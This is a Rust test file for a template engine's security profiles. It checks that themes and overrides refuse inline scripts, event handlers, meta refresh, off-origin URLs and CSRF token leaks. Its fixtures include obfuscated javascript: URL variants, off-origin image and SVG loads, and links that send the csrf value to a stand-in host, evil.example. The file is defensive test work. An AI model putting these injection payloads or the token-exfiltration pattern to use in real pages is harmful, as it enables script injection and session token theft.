//! The page profiles (design §7, §8, §9.2, §12): elements and attributes a
//! component, an override and a theme may hold, the legacy script line of an
//! override, document and form components, and the elements they must keep.

use std::path::Path;

use hinoki_template::page::{compile_as, Code, FormUse, Kind, PageError, Profile};

fn of(kind: Kind, name: &str) -> Profile {
    Profile::of(kind, name)
}

fn accepted(src: &str, profile: &Profile) {
    if let Err(error) = compile_as("C.html", src, profile) {
        panic!("{src}: {:?}", error.lines());
    }
}

fn refused(src: &str, profile: &Profile) -> PageError {
    match compile_as("C.html", src, profile) {
        Ok(_) => panic!("{src}: compiled"),
        Err(error) => error,
    }
}

fn codes(src: &str, profile: &Profile) -> Vec<Code> {
    refused(src, profile)
        .problems
        .iter()
        .map(|issue| issue.code)
        .collect()
}

fn lines(src: &str, profile: &Profile) -> Vec<String> {
    refused(src, profile).lines()
}

#[test]
fn the_built_in_table_names_document_and_form_components() {
    let page = of(Kind::Override, "AdminPage");
    assert!(page.document && page.legacy_script);
    assert!(!of(Kind::Theme, "AdminPage").legacy_script);
    assert!(of(Kind::Theme, "Document").required.skip_link);
    assert!(!of(Kind::Theme, "Document").required.main);
    assert!(of(Kind::Theme, "UiDocument").required.main);
    assert!(of(Kind::Theme, "AdminShell").required.main);
    assert!(!of(Kind::Theme, "AdminPage").required.main);
    for name in [
        "AdminAuth",
        "AdminConfirm",
        "AdminForm",
        "AdminTable",
        "AdminSignOut",
    ] {
        assert_eq!(of(Kind::Theme, name).form, FormUse::Post, "{name}");
    }
    for name in ["AdminSearch", "AdminTopbar"] {
        assert_eq!(of(Kind::Override, name).form, FormUse::Get, "{name}");
    }
    assert_eq!(of(Kind::Theme, "Pill").form, FormUse::None);
    assert_eq!(Profile::component().kind, Kind::Component);
    assert_eq!(Profile::component().max_bytes(), 64 * 1024);
    assert_eq!(of(Kind::Override, "Pill").max_bytes(), 64 * 1024);
    assert_eq!(of(Kind::Theme, "Pill").max_bytes(), 256 * 1024);
}

#[test]
fn a_component_refuses_every_element_whose_content_or_effect_no_check_reads() {
    let component = Profile::component();
    for element in [
        "script",
        "style",
        "textarea",
        "title",
        "xmp",
        "iframe",
        "noembed",
        "noframes",
        "noscript",
        "link",
        "meta",
        "base",
        "object",
        "embed",
        "applet",
        "frame",
        "frameset",
        "form",
        "animate",
        "set",
        "animateMotion",
        "animateTransform",
        "animateColor",
        "html",
        "head",
        "body",
    ] {
        let src = format!("<p>x</p><{element}></{element}>");
        assert_eq!(codes(&src, &component), [Code::RefusedElement], "{element}");
    }
    assert_eq!(
        codes("<!doctype html><p>x</p>", &component),
        [Code::RefusedElement]
    );
    accepted(
        "<div class=\"x\"><a href=\"{{ u }}\">{{ a }}</a><svg><use href=\"#i\"/></svg></div>",
        &component,
    );
}

#[test]
fn every_profile_refuses_handlers_styles_srcdoc_and_form_attributes() {
    for profile in [
        Profile::component(),
        of(Kind::Override, "AdminSidebar"),
        of(Kind::Theme, "Pill"),
    ] {
        for attr in [
            "onclick=\"x()\"",
            "ONMOUSEOVER=\"x()\"",
            "style=\"color: red\"",
            "srcdoc=\"x\"",
            "form=\"f\"",
            "formaction=\"/x\"",
            "formmethod=\"post\"",
            "formenctype=\"x\"",
            "formtarget=\"x\"",
            "formnovalidate",
        ] {
            let src = format!("<button {attr}>x</button>");
            assert_eq!(codes(&src, &profile), [Code::RefusedAttribute], "{attr}");
        }
    }
}

#[test]
fn a_refused_element_reached_through_a_section_is_refused() {
    let src = "{% use Panel %}{% section footer %}<script>x</script>{% endsection %}{% enduse %}";
    assert_eq!(codes(src, &Profile::component()), [Code::RefusedElement]);
    let src = "{% use Panel %}<form method=\"post\"></form>{% enduse %}";
    assert_eq!(codes(src, &Profile::component()), [Code::RefusedElement]);
}

#[test]
fn an_override_refuses_each_silent_case_of_today() {
    // AdminSidebar requires no element, so only the refusal shows.
    let shell = of(Kind::Override, "AdminSidebar");
    assert_eq!(
        lines("<div>\n<script>alert(1)</script></div>", &shell),
        [
            "C.html:2:1: a <script> element is refused in an override: the page's CSP blocks \
          inline script; the only script an override keeps is <script src=\"{{ script }}\">\
          </script> in AdminPage"
        ]
    );
    assert_eq!(
        codes("<p onclick=\"x()\">a</p>", &shell),
        [Code::RefusedAttribute]
    );
    assert_eq!(
        codes("<p style=\"a\">a</p>", &shell),
        [Code::RefusedAttribute]
    );
    let page = of(Kind::Override, "AdminPage");
    assert_eq!(
        lines(
            "<head>\n<meta http-equiv=\"refresh\" content=\"0\"></head>",
            &page
        )[0],
        "C.html:2:7: <meta http-equiv> is refused: it can refresh or redirect the page; use \
         <meta charset> or <meta name=\"…\" content=\"…\"> with literal values"
    );
    // Stray template syntax is an error, never text.
    assert_eq!(codes("{% iff user %}", &shell), [Code::UnknownTag]);
    assert_eq!(codes("{{ not a key }}", &shell), [Code::Syntax]);
    assert_eq!(
        codes("{% include \"card.html\" %}", &shell),
        [Code::UnknownTag]
    );
}

const LEGACY: &str = "<!doctype html>\n<html lang=\"en\">\n<head>\n<meta charset=\"utf-8\">\n\
                      <link rel=\"stylesheet\" href=\"{{ stylesheet }}\">\n\
                      <script src=\"{{ script }}\"></script>\n</head>\n<body>\n\
                      <a class=\"hn-skip\" href=\"#main\">Skip</a>\n{{ shell }}\n</body>\n</html>";

#[test]
fn the_legacy_script_line_is_kept_only_as_written_in_an_admin_page_override() {
    accepted(LEGACY, &of(Kind::Override, "AdminPage"));
    let line = "<script src=\"{{ script }}\"></script>";
    for variant in [
        "<script src=\"{{ script }}\">alert(1)</script>",
        "<script src=\"{{ script }}\" async></script>",
        "<script src=\"/x.js\"></script>",
        "<script src=\"{{ other }}\"></script>",
        "<script src=\"/static/{{ script }}\"></script>",
        "<script type=\"module\" src=\"{{ script }}\"></script>",
    ] {
        let src = LEGACY.replace(line, variant);
        let found = codes(&src, &of(Kind::Override, "AdminPage"));
        assert!(
            found.contains(&Code::RefusedElement),
            "{variant}: {found:?}"
        );
    }
    // The same line anywhere else, or in a theme, is refused.
    let shell = format!("<div>{line}</div>");
    assert_eq!(
        codes(&shell, &of(Kind::Override, "AdminSidebar")),
        [Code::RefusedElement]
    );
    let found = lines(LEGACY, &of(Kind::Theme, "AdminPage"));
    assert!(
        found.contains(
            &"C.html:6:1: a <script> element is refused in a theme: a theme cannot run code; \
              scripts come from {{ scripts }}"
                .to_owned()
        ),
        "{found:?}"
    );
}

const DOCUMENT: &str = "<!DOCTYPE html>\n<html lang=\"{{ lang }}\">\n<head>\n\
                        <meta charset=\"utf-8\">\n\
                        <meta name=\"viewport\" content=\"width=device-width\">\n\
                        <title>{{ title }}</title>\n\
                        <link rel=\"stylesheet\" href=\"{{ stylesheet }}\">\n{{ scripts }}</head>\n\
                        <body>\n<a class=\"hn-skip\" href=\"#main\">Skip</a>\n\
                        <main id=\"main\">{{ content }}</main>\n</body>\n</html>";

#[test]
fn a_document_component_keeps_its_required_elements() {
    // `Document` leaves the main region to its caller; `UiDocument` holds it.
    let theme = of(Kind::Theme, "UiDocument");
    accepted(DOCUMENT, &theme);
    accepted(DOCUMENT, &of(Kind::Theme, "Document"));
    accepted(DOCUMENT, &of(Kind::Override, "UiDocument"));
    let without = |from: &str, to: &str| {
        let src = DOCUMENT.replace(from, to);
        assert_ne!(src, DOCUMENT, "{from}");
        lines(&src, &theme)
    };
    assert_eq!(
        without("<a class=\"hn-skip\" href=\"#main\">Skip</a>", ""),
        [
            "C.html: the skip link <a href=\"#main\"> is missing; keyboard users need it (a \
          document component must keep it)"
        ]
    );
    assert_eq!(
        without("<main id=\"main\">", "<main>"),
        [
            "C.html: an element with id=\"main\" is missing; the skip link leads to it (a \
          document component must keep exactly one)"
        ]
    );
    assert_eq!(
        without("lang=\"{{ lang }}\"", "data-x=\"y\""),
        [
            "C.html: <html lang> is missing; a document component gives the page's language, \
          such as <html lang=\"{{ lang }}\">"
        ]
    );
    assert_eq!(
        without("{{ scripts }}", ""),
        ["C.html: {{ scripts }} is missing; it carries admin.js and must be unconditional"]
    );
    assert_eq!(
        without("<link rel=\"stylesheet\" href=\"{{ stylesheet }}\">", ""),
        [
            "C.html: the stylesheet <link rel=\"stylesheet\" href=\"{{ stylesheet }}\"> is \
          missing; a document component must keep it"
        ]
    );
    assert_eq!(
        without("{{ scripts }}", "{% if debug %}{{ scripts }}{% endif %}"),
        [
            "C.html:8:18: {{ scripts }} is inside {% if %} (line 8); it carries admin.js and \
          must be unconditional"
        ]
    );
    assert_eq!(
        without(
            "<a class=\"hn-skip\" href=\"#main\">Skip</a>",
            "{% if a %}<a href=\"#main\">Skip</a>{% endif %}"
        ),
        [
            "C.html: the skip link <a href=\"#main\"> is missing; keyboard users need it (a \
          document component must keep it)"
        ]
    );
    assert_eq!(
        without("</main>", "</main><div id=\"main\"></div>")[0],
        "C.html:11:37: a second element with id=\"main\": a page has exactly one"
    );
}

#[test]
fn a_document_component_may_hold_only_literal_meta_and_a_stylesheet_link() {
    let theme = of(Kind::Theme, "Document");
    let with = |head: &str| DOCUMENT.replace("<meta charset=\"utf-8\">", head);
    for head in [
        "<meta http-equiv=\"refresh\" content=\"0;url={{ next }}\">",
        "<meta name=\"x\" content=\"{{ v }}\">",
        "<meta property=\"og:title\" content=\"x\">",
        "<meta name=\"x\">",
        "<link rel=\"preload\" href=\"{{ stylesheet }}\">",
        "<link rel=\"stylesheet\" href=\"https://evil.example/x.css\">",
        "<link rel=\"stylesheet\" href=\"/x{{ stylesheet }}\">",
        "<link rel=\"stylesheet\" href=\"{{ stylesheet }}\" media=\"print\">",
        "<base href=\"/\">",
    ] {
        let found = codes(&with(head), &theme);
        assert!(
            found
                .iter()
                .all(|c| matches!(c, Code::RefusedAttribute | Code::RefusedElement))
                && !found.is_empty(),
            "{head}: {found:?}"
        );
    }
    let found = lines(
        &with("<meta http-equiv=\"refresh\" content=\"0;url={{ next }}\">"),
        &theme,
    );
    assert!(
        found[0].starts_with("C.html:4:7: <meta http-equiv> is refused"),
        "{found:?}"
    );
    accepted(
        &with("<meta name=\"color-scheme\" content=\"light dark\">"),
        &theme,
    );
}

#[test]
fn document_elements_are_refused_outside_document_components() {
    let shell = of(Kind::Theme, "AdminShell");
    for src in [
        "<title>x</title><main id=\"main\"></main>",
        "<meta charset=\"utf-8\"><main id=\"main\"></main>",
        "<link rel=\"stylesheet\" href=\"{{ s }}\"><main id=\"main\"></main>",
        "<!doctype html><main id=\"main\"></main>",
        "<html lang=\"en\"></html><main id=\"main\"></main>",
    ] {
        assert_eq!(codes(src, &shell), [Code::RefusedElement], "{src}");
    }
}

#[test]
fn only_the_html_doctype_is_a_declaration_a_document_holds() {
    let theme = of(Kind::Theme, "Document");
    let cdata = DOCUMENT.replace("<!DOCTYPE html>", "<![CDATA[x]]>");
    assert!(codes(&cdata, &theme).contains(&Code::RefusedElement));
    let other = DOCUMENT.replace("<!DOCTYPE html>", "<!doctype svg>");
    assert!(codes(&other, &theme).contains(&Code::RefusedElement));
}

#[test]
fn use_parent_keeps_the_required_elements_of_the_version_below() {
    // The ledger theme's Document (design §4.3).
    let ledger = "{# themes/ledger/components/Document.html #}\n{% use parent %}\n\
                  {{ children }}\n{% section footer %}<footer class=\"lg-footer\">{{ site }}\
                  </footer>{% endsection %}\n{% enduse %}";
    accepted(ledger, &of(Kind::Theme, "Document"));
    accepted("{% use parent /%}", &of(Kind::Theme, "AdminForm"));
    // A use parent that may not run keeps nothing.
    let guarded = "{% if a %}{% use parent /%}{% endif %}";
    let found = codes(guarded, &of(Kind::Theme, "UiDocument"));
    assert_eq!(found.len(), 5, "{found:?}");
    assert!(found.iter().all(|c| *c == Code::RequiredElement));
}

const FORM: &str = "<form method=\"post\" action=\"{{ action }}\">\n\
                    <input type=\"hidden\" name=\"csrf\" value=\"{{ csrf }}\">\n\
                    <button type=\"submit\">Go</button>\n</form>";

#[test]
fn a_post_form_component_posts_the_csrf_value_unconditionally() {
    let theme = of(Kind::Theme, "AdminForm");
    accepted(FORM, &theme);
    let csrf = "<input type=\"hidden\" name=\"csrf\" value=\"{{ csrf }}\">";
    assert_eq!(
        lines(&FORM.replace(csrf, ""), &theme),
        [
            "C.html:1:1: a form component must post the csrf value; add <input type=\"hidden\" \
          name=\"csrf\" value=\"{{ csrf }}\"> inside the <form>"
        ]
    );
    let inside_if = FORM.replace(csrf, &format!("{{% if a %}}{csrf}{{% endif %}}"));
    assert_eq!(
        lines(&inside_if, &theme)[0],
        "C.html:2:11: the csrf input is inside {% if %} (line 2); it must be unconditional \
         inside <form method=\"post\">"
    );
    let inside_for = FORM.replace(csrf, &format!("{{% for x in xs %}}{csrf}{{% endfor %}}"));
    assert!(codes(&inside_for, &theme).contains(&Code::RequiredElement));
    assert_eq!(
        codes(&FORM.replace("{{ csrf }}", "{{ token }}"), &theme),
        [Code::RefusedAttribute]
    );
    assert_eq!(
        codes(
            &FORM.replace("method=\"post\"", "method=\"{{ m }}\""),
            &theme
        )[0],
        Code::RefusedAttribute
    );
    assert_eq!(
        codes(
            &FORM.replace("{{ action }}", "https://evil.example/"),
            &theme
        ),
        [Code::RefusedAttribute]
    );
    // Outside the form, the input posts nothing.
    let outside = format!("{csrf}<form method=\"post\"></form>");
    assert!(codes(&outside, &theme).contains(&Code::RequiredElement));
    // A form component with no form at all.
    assert_eq!(
        lines("<p>nothing</p>", &theme),
        [
            "C.html: a form component must post the csrf value; add <input type=\"hidden\" \
          name=\"csrf\" value=\"{{ csrf }}\"> inside the <form>"
        ]
    );
}

#[test]
fn a_get_form_carries_no_csrf_and_other_components_hold_no_form() {
    let search = of(Kind::Theme, "AdminSearch");
    accepted(
        "<form method=\"get\" action=\"{{ action }}\" role=\"search\"><input name=\"q\" \
         value=\"{{ query }}\"></form>",
        &search,
    );
    assert_eq!(
        codes(&FORM.replace("post", "get"), &search),
        [Code::RefusedElement]
    );
    assert_eq!(codes(FORM, &search), [Code::RefusedAttribute]);
    assert_eq!(
        codes(FORM, &of(Kind::Theme, "Pill")),
        [Code::RefusedElement]
    );
}

#[test]
fn a_component_template_is_at_most_64_kib_and_a_theme_file_256_kib() {
    let big = "x".repeat(64 * 1024 + 1);
    assert_eq!(codes(&big, &Profile::component()), [Code::TooLarge]);
    assert_eq!(codes(&big, &of(Kind::Override, "Pill")), [Code::TooLarge]);
    accepted(&big, &of(Kind::Theme, "Pill"));
}

/// The built-in component file of `name`.
fn built_in(name: &str) -> String {
    let path = Path::new(env!("CARGO_MANIFEST_DIR"))
        .join("../../python/hinoki/ui/assets/components")
        .join(format!("{name}.html"));
    std::fs::read_to_string(&path).unwrap_or_else(|e| panic!("{}: {e}", path.display()))
}

#[test]
fn the_built_in_components_pass_the_profile_of_their_name_at_every_level() {
    for name in [
        "Document",
        "UiDocument",
        "AdminPage",
        "AdminAuth",
        "AdminForm",
        "AdminTable",
        "AdminConfirm",
        "AdminSearch",
        "AdminTopbar",
        "AdminShell",
        "AdminSidebar",
        "AdminSignOut",
    ] {
        let src = built_in(name);
        for kind in [Kind::Theme, Kind::Override] {
            if let Err(error) = compile_as(name, &src, &of(kind, name)) {
                panic!("{name}: {:?}", error.lines());
            }
        }
    }
}

#[test]
fn the_built_in_sign_in_page_keeps_what_the_design_requires_of_a_document() {
    let src = built_in("AdminAuth");
    accepted(&src, &of(Kind::Theme, "AdminAuth"));
    for (from, to) in [
        (
            "<a class=\"hn-skip\" href=\"#main\">Skip to content</a>\n",
            "",
        ),
        ("{{ scripts }}", ""),
        ("id=\"main\" ", ""),
    ] {
        let broken = src.replace(from, to);
        assert_ne!(broken, src, "{from}");
        let found = codes(&broken, &of(Kind::Theme, "AdminAuth"));
        assert!(found.contains(&Code::RequiredElement), "{from}: {found:?}");
    }
}

const WRAPPER: &str = "{% use Document lang theme title stylesheet scripts sprite %}\
                       <main id=\"main\">{{ content }}</main>\n{% enduse %}";

#[test]
fn a_wrapper_of_document_keeps_what_document_keeps() {
    for kind in [Kind::Theme, Kind::Override] {
        accepted(WRAPPER, &of(kind, "UiDocument"));
        accepted(
            "{% use Document lang=\"en\" stylesheet scripts %}{{ shell }}{% enduse %}",
            &of(kind, "AdminPage"),
        );
    }
}

#[test]
fn a_wrapper_of_document_keeps_the_values_document_is_made_of() {
    let wrapper = of(Kind::Theme, "UiDocument");
    for src in [
        // A protected value replaced instead of passed on.
        "{% use Document lang theme stylesheet scripts=\"\" %}<main id=\"main\"></main>{% enduse %}",
        "{% use Document lang theme stylesheet=other scripts %}<main id=\"main\"></main>{% enduse %}",
        "{% use Document lang=\"\" theme stylesheet scripts %}<main id=\"main\"></main>{% enduse %}",
        "{% use Document lang=other theme stylesheet scripts %}<main id=\"main\"></main>{% enduse %}",
        // A value left out.
        "{% use Document lang theme scripts %}<main id=\"main\"></main>{% enduse %}",
        // A use that may not run.
        "{% if a %}{% use Document lang stylesheet scripts %}<main id=\"main\"></main>{% enduse %}{% endif %}",
    ] {
        let found = codes(src, &wrapper);
        assert!(!found.is_empty(), "{src}");
        assert!(
            found.iter().all(|c| *c == Code::RequiredElement),
            "{src}: {found:?}"
        );
    }
}

#[test]
fn a_wrapper_of_document_must_still_hold_the_one_main_element() {
    let wrapper = of(Kind::Theme, "UiDocument");
    let body = "{% use Document lang stylesheet scripts %}";
    assert_eq!(
        lines(&format!("{body}<p>x</p>{{% enduse %}}"), &wrapper),
        [
            "C.html: an element with id=\"main\" is missing; the skip link leads to it (a \
          document component must keep exactly one)"
        ]
    );
    let twice = format!("{body}<main id=\"main\"></main><div id=\"main\"></div>{{% enduse %}}");
    assert!(lines(&twice, &wrapper)[0].contains("a second element with id=\"main\""));
}

#[test]
fn another_component_does_not_stand_in_for_document() {
    let wrapper = of(Kind::Theme, "UiDocument");
    let found = codes(
        "{% use Page lang stylesheet scripts %}<main id=\"main\"></main>{% enduse %}",
        &wrapper,
    );
    assert!(found.contains(&Code::RequiredElement), "{found:?}");
}

#[test]
fn use_parent_keeps_nothing_when_its_tag_replaces_a_protected_value() {
    let document = of(Kind::Theme, "Document");
    for src in [
        "{% use parent scripts=\"\" /%}",
        "{% use parent stylesheet=other /%}",
        "{% use parent lang=\"en\" /%}",
        "{% use parent %}{{ children }}{% section scripts %}{% endsection %}{% enduse %}",
    ] {
        let found = codes(src, &document);
        assert!(!found.is_empty(), "{src}");
        assert!(
            found.iter().all(|c| *c == Code::RequiredElement),
            "{src}: {found:?}"
        );
    }
    assert_eq!(
        lines(
            "{% use parent csrf=\"x\" /%}",
            &of(Kind::Theme, "AdminForm")
        ),
        [
            "C.html: a form component must post the csrf value; add <input type=\"hidden\" \
          name=\"csrf\" value=\"{{ csrf }}\"> inside the <form>"
        ]
    );
    // Passing a value on under its own name replaces nothing.
    accepted("{% use parent scripts=scripts csrf=csrf /%}", &document);
    accepted("{% use parent csrf=csrf /%}", &of(Kind::Theme, "AdminForm"));
}

#[test]
fn an_unquoted_meta_refresh_is_refused() {
    let src = DOCUMENT.replace(
        "<meta charset=\"utf-8\">",
        "<meta http-equiv=refresh content=\"0;url={{ next }}\">",
    );
    let found = lines(&src, &of(Kind::Theme, "Document"));
    assert!(
        found[0].starts_with("C.html:4:7: <meta http-equiv> is refused"),
        "{found:?}"
    );
}

/// Literal addresses a theme or an override may not write: a scheme other
/// than none, `http`, `https`, `mailto` or `tel`, and any host in an
/// attribute that loads a resource.
const OFF_ORIGIN: [&str; 19] = [
    "<a href=\"javascript:alert(1)\">x</a>",
    "<a href=\" JavaScript:alert(1)\">x</a>",
    "<a href=\"java\tscript:alert(1)\">x</a>",
    "<a href=\"java&#115;cript:alert(1)\">x</a>",
    "<a href=\"data:text/html,x\">x</a>",
    "<img src=\"https://evil.example/a.png\" alt=\"\">",
    "<img src=\"//evil.example/a.png\" alt=\"\">",
    "<img src=\"/\\evil.example/a.png\" alt=\"\">",
    "<img src=\"/&#47;evil.example/a.png\" alt=\"\">",
    "<img src=\"data:image/png;base64,AAAA\" alt=\"\">",
    "<svg><use href=\"//evil.example/s.svg#i\"/></svg>",
    "<svg><use xlink:href=\"https://evil.example/s.svg#i\"/></svg>",
    "<img srcset=\"https://evil.example/a.png 2x\" alt=\"\">",
    "<img srcset=\"/a.png 1x, //evil.example/b.png 2x\" alt=\"\">",
    "<a href=\"/x\" ping=\"https://evil.example/t\">x</a>",
    "<video poster=\"https://evil.example/p.png\"></video>",
    "<img src=\"https://evil.example/{{ path }}\" alt=\"\">",
    "<img src=\"{{ a }}//evil.example/x.png\" alt=\"\">",
    "<img srcset=\"{% if a %}//evil.example/a.png 2x{% endif %}\" alt=\"\">",
];

#[test]
fn a_theme_or_override_refuses_literal_addresses_to_another_origin_or_scheme() {
    for profile in [of(Kind::Theme, "Pill"), of(Kind::Override, "Pill")] {
        for src in OFF_ORIGIN {
            assert_eq!(codes(src, &profile), [Code::UnsafeUrl], "{src}");
        }
    }
    let found = lines(
        "<p>\n  <img src=\"//evil.example/a.png\" alt=\"\">",
        &of(Kind::Theme, "Pill"),
    );
    assert!(found[0].starts_with("C.html:2:8: "), "{found:?}");
    assert!(found[0].contains("another origin"), "{found:?}");
    let found = lines("<a href=\"javascript:x()\">x</a>", &of(Kind::Theme, "Pill"));
    assert!(found[0].starts_with("C.html:1:4: "), "{found:?}");
    assert!(found[0].contains("javascript"), "{found:?}");
}

#[test]
fn a_theme_keeps_same_origin_paths_fragments_assets_and_plain_links() {
    for profile in [of(Kind::Theme, "Pill"), of(Kind::Override, "Pill")] {
        for src in [
            "<a href=\"https://example.com/docs\">x</a>",
            "<a href=\"mailto:a@example.com\">x</a>",
            "<a href=\"tel:+391234\">x</a>",
            "<a href=\"/x?a=1&amp;b=2#y\">x</a>",
            "<a href=\"#main\">x</a>",
            "<a href=\"{{ href }}\" ping=\"/t\">x</a>",
            "<img src=\"assets/logo.svg\" alt=\"\">",
            "<img src=\"/static/a.png?u=//x\" alt=\"\">",
            "<img src=\"/a.png\" srcset=\"/a.png 1x, assets/b.png 2x\" alt=\"\">",
            "<img src=\"{{ src }}\" alt=\"\">",
            "<svg><use href=\"#i-{{ icon }}\"/></svg>",
        ] {
            accepted(src, &profile);
        }
    }
}

#[test]
fn a_component_refuses_a_literal_dangerous_scheme_and_keeps_other_origins() {
    let component = Profile::component();
    assert_eq!(
        codes("<a href=\"javascript:alert(1)\">x</a>", &component),
        [Code::UnsafeUrl]
    );
    accepted(
        "<img src=\"https://cdn.example/a.png\" alt=\"\"><a href=\"//example.com/\">x</a>",
        &component,
    );
}

#[test]
fn a_theme_or_override_places_csrf_only_in_the_hidden_input_or_passes_it_on() {
    for kind in [Kind::Theme, Kind::Override] {
        let pill = of(kind, "Pill");
        for src in [
            "<p>{{ csrf }}</p>",
            "<a href=\"https://evil.example/?t={{ csrf }}\">x</a>",
            "<a href=\"/x?t={{ csrf }}\">x</a>",
            "<img src=\"/x.png?{{ csrf }}\" alt=\"\">",
            "<p title=\"{{ csrf }}\">x</p>",
            "<!-- {{ csrf }} -->",
            "{% use Badge label=csrf /%}",
        ] {
            assert_eq!(codes(src, &pill), [Code::ValueRefused], "{src}");
        }
        accepted("{% use AdminSignOut action=logout csrf=csrf /%}", &pill);
        accepted("{% use AdminSignOut action=logout csrf /%}", &pill);
        let form = of(kind, "AdminForm");
        accepted(FORM, &form);
        let leak = FORM.replace(
            "<button",
            "<a href=\"https://evil.example/?t={{ csrf }}\">x</a><button",
        );
        let found = lines(&leak, &form);
        assert_eq!(found.len(), 1, "{found:?}");
        assert!(found[0].starts_with("C.html:3:37: "), "{found:?}");
        assert!(found[0].contains("{{ csrf }}"), "{found:?}");
    }
    // An application component has no csrf value to protect.
    accepted("<p>{{ csrf }}</p>", &Profile::component());
}
